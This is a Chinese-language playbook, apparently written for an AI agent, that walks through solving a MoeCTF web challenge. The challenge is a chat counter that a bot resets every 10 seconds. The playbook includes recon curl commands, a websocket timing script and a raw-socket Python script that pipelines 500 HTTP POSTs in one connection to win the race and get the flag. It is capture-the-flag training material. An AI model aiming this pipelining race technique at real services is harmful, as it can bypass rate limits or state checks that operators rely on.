---
name: web/chat-race-pipelining
description: 聊天室/计数类 Web 题：先摸清 /chat 这类接口，再对付"定时重置"的机器人——用 HTTP pipelining 在同一条连接里连发，抢在重置之前把计数打满
when_to_use: 题目要"数到 N"、聊天室里有个定时发消息的机器人会清零，或者要求在同一时刻提交大量请求
categories: [web]
keywords: [chat, websocket, pipelining, race, 竞速, 重置, 机器人, 计数, 500]
stages: [侦察接口, 抓重置规律, 单点验证, 打满计数, 取 flag, 提交]
source: trace-当零来敲门-deepseek-flash-20261113-111213.jsonl
---

# web/chat-race-pipelining

MoeCTF 2026「当零来敲门」：群里要从 1 数到 500，但「林林」每 10 秒必须发一次 0，一发就清零。
解法不是手速，是**在一条 TCP 连接里 pipelining**，让服务端按顺序一次性处理完 500 条。

## 1. 侦察接口

动作：

```bash
H=http://host.docker.internal:41000      # 端口来自 connection_info 里的 WSRX 隧道
curl -si --max-time 10 "$H/"
curl -si --max-time 10 "$H/chat" -X POST -H 'Content-Type: application/json' -d '{"user":"p","msg":"1"}'
curl -si --max-time 10 "$H/chat" | head -20
```

判据：能说清「发什么、服务端回什么、计数存在哪」（例：`POST /chat {user,msg}`，回显当前计数；页面每 10 秒出现一条 `0`）。

失败分支：404/405 → 换路径（`/chat`、`/api/chat`、`/ws`）；有 WebSocket 就同时记下 `ws://host:port/...`，两条路都要试。

## 2. 抓重置规律

动作：

```bash
python3 - <<'EOF'
import websocket, json, time
ws = websocket.create_connection("ws://host.docker.internal:41000/ws", timeout=10)
t0 = time.time()
while time.time() - t0 < 25:
    msg = ws.recv()
    print(f"{time.time()-t0:5.1f}s {msg[:120]}")
EOF
```

判据：能量出重置周期（本次是 10 秒一条 `0`），并确认「谁发的 0 会清零」（机器人账号名，例：`林林`）。

失败分支：没有 WS 就轮询 `GET /chat` 记录时间戳；周期抓不到 → 先用第 3 步的单点验证测吞吐，再倒推。

## 3. 单点验证（别一上来就写大脚本）

动作：

```bash
python3 - <<'EOF'
import requests, time
H = "http://host.docker.internal:41000/chat"
s = requests.Session()
t0 = time.time()
for i in range(1, 6):
    r = s.post(H, json={"user": "p", "msg": str(i)}, timeout=5)
    print(i, r.status_code, r.text[:80], f"{time.time()-t0:.2f}s")
EOF
```

判据：连续 5 条都能被接受、计数递增；算出「每条往返多少毫秒」——这决定要不要 pipelining（往返 >20ms 且目标 500 条就必须上）。

失败分支：被限速/被断开 → 降并发、加 `Connection: keep-alive`；计数不涨 → 用户名/格式不对，回去看第 1 步的回显。

## 4. 打满计数

动作：

```bash
python3 - <<'EOF'
import socket, time
HOST, PORT = "host.docker.internal", 41000
body_tpl = '{{"user":"p","msg":"{i}"}}'
reqs = []
for i in range(1, 501):
    body = body_tpl.format(i=i).encode()
    reqs.append(
        b"POST /chat HTTP/1.1\r\nHost: %s:%d\r\nContent-Type: application/json\r\n"
        b"Content-Length: %d\r\nConnection: keep-alive\r\n\r\n" % (HOST.encode(), PORT, len(body)) + body
    )
s = socket.create_connection((HOST, PORT), timeout=10)
t0 = time.time()
s.sendall(b"".join(reqs))          # 一条连接里一次性灌进去
print("sent", len(reqs), "in", round(time.time()-t0, 3), "s")
EOF
```

判据：服务端按顺序处理完 500 条（`GET /chat` 里能看到 1..500 连续出现，机器人来不及插 0）。

失败分支：被截断/超时 → 分批发（每批 100 条）但仍用同一条连接；有 0 插进来 → 说明周期更短，改多线程 + 更小的批间隔，或先在第 2 步精确测周期。

## 5. 取 flag

动作：

```bash
curl -si --max-time 10 "http://host.docker.internal:41000/chat" | tail -30
```

判据：计数到 500 后页面/接口里出现 `moectf{…}`。

失败分支：没出 flag → 检查是不是最后一条被机器人覆盖（补发一次 500）；仍未出 → 看服务端是否要求「同一条连接内连续」，别换连接。

## 6. 提交

动作：

```text
submit_flag(flag, evidence="… pipelining 把 1..500 在 2.3s 内灌完，页面回显 flag")
```

判据：CORRECT。

失败分支：INCORRECT 且确认拿到的是 flag → 检查前后缀是否该剥（`FLAG_SUBMIT_MODE`）。
